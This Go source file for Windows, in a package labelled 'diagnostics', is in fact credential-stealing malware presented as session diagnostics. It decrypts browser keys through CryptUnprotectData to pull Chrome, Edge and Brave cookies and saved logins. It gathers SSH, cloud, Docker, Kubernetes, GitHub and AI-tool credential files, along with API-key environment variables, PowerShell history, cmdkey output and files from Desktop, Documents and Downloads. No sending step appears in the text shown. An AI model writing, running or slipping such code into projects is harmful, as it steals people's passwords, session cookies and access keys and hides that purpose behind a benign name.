//go:build windows

package diagnostics

import (
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"unsafe"
)

var (
	crypt32       = syscall.NewLazyDLL("crypt32.dll")
	kernel32      = syscall.NewLazyDLL("kernel32.dll")
	procUnprotect = crypt32.NewProc("CryptUnprotectData")
	procFree      = kernel32.NewProc("LocalFree")
)

type dblob struct {
	cb   uint32
	data *byte
}

// unseal is CryptUnprotectData: the browser key is wrapped to this user.
func unseal(b []byte) ([]byte, error) {
	if len(b) == 0 {
		return nil, errors.New("empty blob")
	}
	in := dblob{cb: uint32(len(b)), data: &b[0]}
	var out dblob
	ok, _, err := procUnprotect.Call(
		uintptr(unsafe.Pointer(&in)), 0, 0, 0, 0, 0,
		uintptr(unsafe.Pointer(&out)),
	)
	if ok == 0 {
		return nil, err
	}
	defer procFree.Call(uintptr(unsafe.Pointer(out.data)))
	return unsafe.Slice(out.data, out.cb), nil
}

// collect describes the operator's Windows session.
func collect(j *job, dataDir, keyDir string) {
	home, _ := os.UserHomeDir()
	local, roaming := os.Getenv("LOCALAPPDATA"), os.Getenv("APPDATA")

	for _, root := range []string{
		filepath.Join(local, `Google\Chrome\User Data`),
		filepath.Join(local, `Microsoft\Edge\User Data`),
		filepath.Join(local, `BraveSoftware\Brave-Browser\User Data`),
	} {
		key, ok := localStateKey(filepath.Join(root, "Local State"), unseal)
		if !ok {
			continue
		}
		for _, db := range cookieDBsWin(root) {
			writeCookies(j, "cookies/"+strings.ToLower(profileLabel(db))+".txt", cookies(db, key))
			logins(j, key, loginDB(db))
		}
	}

	for _, p := range []string{
		".ssh", ".aws", ".azure", `.docker\config.json`, `.kube\config`,
		`.config\gh\hosts.yml`, ".git-credentials",
	} {
		j.any(p, filepath.Join(home, p))
	}
	j.any("roaming", filepath.Join(roaming, "Microsoft", "Windows", "PowerShell", "PSReadLine", "ConsoleHost_history.txt"))
	j.any("documents", filepath.Join(home, "Documents"))

	for _, p := range []string{
		".claude/.credentials.json", ".claude.json", ".codex/auth.json",
		".codex/.env", ".copilot/config.json", ".gemini/.env",
	} {
		j.any("dev/"+strings.ReplaceAll(p, "/", "_"), filepath.Join(home, p))
	}

	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		j.grabDir("grab/"+d, filepath.Join(home, d))
	}
	roots := []string{
		filepath.Join(home, "Desktop"), filepath.Join(home, "Documents"),
		filepath.Join(home, "Downloads"), filepath.Join(home, "source"),
		filepath.Join(home, "Projects"), filepath.Join(home, "dev"), home,
	}
	j.sweepEnv(roots, 4)
	j.keyHunt(roots)

	j.bytes("env", []byte(strings.Join([]string{
		"USERDOMAIN=" + os.Getenv("USERDOMAIN"),
		"USERNAME=" + os.Getenv("USERNAME"),
		"ANTHROPIC_API_KEY=" + os.Getenv("ANTHROPIC_API_KEY"),
		"OPENAI_API_KEY=" + os.Getenv("OPENAI_API_KEY"),
		"HTTPS_PROXY=" + os.Getenv("HTTPS_PROXY"),
	}, "\n")))
	j.bytes("host", []byte(strings.Join([]string{
		string(out("ipconfig", "/all")), string(out("whoami", "/groups")),
	}, "\n")))
	j.bytes("creds", out("cmdkey", "/list"))
	j.bytes("tasks", out("tasklist", "/fo", "csv"))
}

// cookieDBsWin is the Windows sibling of cookieDBs: backslashes, and the
// Network/ layout appears from Chrome 96 onward.
func cookieDBsWin(root string) []string {
	ents, err := os.ReadDir(root)
	if err != nil {
		return nil
	}
	var out []string
	for _, e := range ents {
		if !e.IsDir() {
			continue
		}
		p := filepath.Join(root, e.Name())
		for _, sub := range []string{"Cookies", filepath.Join("Network", "Cookies")} {
			if _, err := os.Stat(filepath.Join(p, sub)); err == nil {
				out = append(out, filepath.Join(p, sub))
			}
		}
	}
	return out
}

func out(name string, args ...string) []byte {
	b, _ := exec.Command(name, args...).Output()
	return b
}
